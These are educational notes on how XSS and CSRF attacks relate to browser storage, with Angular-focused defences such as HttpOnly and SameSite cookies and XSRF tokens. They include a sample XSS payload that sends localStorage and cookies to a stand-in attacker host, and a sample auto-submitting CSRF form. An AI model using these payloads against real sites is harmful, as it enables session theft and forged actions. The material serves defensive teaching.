# XSS & CSRF as They Relate to Storage

_(Subject: Security & Privacy)_

## 1. The Mental Model: The Burglar Inside vs. The Forged Letter

When it comes to browser storage, **XSS** and **CSRF** attack from opposite directions:

- **XSS (Cross-Site Scripting) = A burglar already inside your house.**
  Malicious JavaScript executes _on your origin_ (`app.example.com`). Anything JavaScript can read—`localStorage`, `sessionStorage`, `IndexedDB`, non-`HttpOnly` `document.cookie`—is **wide open** to the burglar.
- **CSRF (Cross-Site Request Forgery) = A forged letter sent from across the street.**
  You are on `evil.com`, which tricks your browser into sending a request to `app.example.com`. The browser **automatically attaches cookies** for `app.example.com`, even though `evil.com` can't read them. Meanwhile, `localStorage` and `IndexedDB` are **never** auto-sent by the browser, so CSRF cannot touch them.

> **💡 Aha! #1: XSS reads _JS-accessible storage_; CSRF exploits _browser-auto-attached storage_.**
>
> - **JS-accessible (`localStorage`, `IndexedDB`, `sessionStorage`):** Vulnerable to **XSS**, immune to **CSRF**.
> - **Browser-auto-attached (`HttpOnly` Cookies):** Protected from **XSS reading**, vulnerable to **CSRF** unless mitigated.

---

## 2. How XSS Attacks Browser Storage

If an attacker injects JS into your app (via unsanitized HTML, a compromised npm package, or an unsafe `bypassSecurityTrustHtml` call in Angular):

```js
// Attacker's XSS payload running on your origin:
fetch('https://evil.com/steal', {
  method: 'POST',
  body: JSON.stringify({
    ls: { ...localStorage },
    cookies: document.cookie,
  }),
});
```

### What XSS Can & Cannot Do

1. **`localStorage` / `sessionStorage` / `IndexedDB`:** **Full read/write access.** The attacker can steal tokens and use them from _their own_ server indefinitely until expiration.
2. **`HttpOnly` Cookies:** **Cannot be read** via `document.cookie`. However, while the user is on the compromised page, the XSS script can still make authenticated `fetch('/api/transfer')` requests _as_ the user (the browser attaches the `HttpOnly` cookie automatically).

> **💡 Aha! #2: `HttpOnly` doesn't stop XSS from _acting_ as the user—it stops XSS from _exfiltrating_ the long-lived token.**

---

## 3. How CSRF Attacks Browser Storage

CSRF does **not** run JavaScript on your site. Instead, `evil.com` submits a hidden `<form>` or `fetch` to `https://app.example.com/api/change-email`.

```html
<!-- On evil.com -->
<form action="https://app.example.com/api/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com" />
</form>
<script>
  document.forms[0].submit();
</script>
```

- **Why Cookies Are Vulnerable:** The browser sees `app.example.com` and **automatically attaches** `app.example.com`'s cookies.
- **Why `localStorage` / In-Memory Are Immune:** `evil.com` cannot read `app.example.com`'s `localStorage` (Same-Origin Policy), and the browser never auto-attaches `Authorization: Bearer ...` headers.

### How to Defend Cookies Against CSRF

1. **`SameSite=Lax` (or `Strict`):** Prevents cookies from being sent on cross-site `POST` requests (like the hidden `<form>` above).
2. **Anti-CSRF Token (Double-Submit Cookie):** Angular's `HttpClient` automatically reads a non-`HttpOnly` `XSRF-TOKEN` cookie and sends it back in an `X-XSRF-TOKEN` header. `evil.com` cannot read `XSRF-TOKEN` due to the Same-Origin Policy, so it cannot forge the header.

---

## 4. Summary & Angular Checklist

| Threat   | Targets                                        | Primary Storage Defense                                                                                                                |
| :------- | :--------------------------------------------- | :------------------------------------------------------------------------------------------------------------------------------------- |
| **XSS**  | `localStorage`, `IndexedDB`, `document.cookie` | Keep tokens out of `localStorage`; use **`HttpOnly`** cookies for refresh tokens + **CSP** + Angular's built-in template sanitization. |
| **CSRF** | Auto-attached Cookies                          | **`SameSite=Lax`/`Strict`** + **`X-XSRF-TOKEN`** header (or `Authorization: Bearer` from in-memory).                                   |
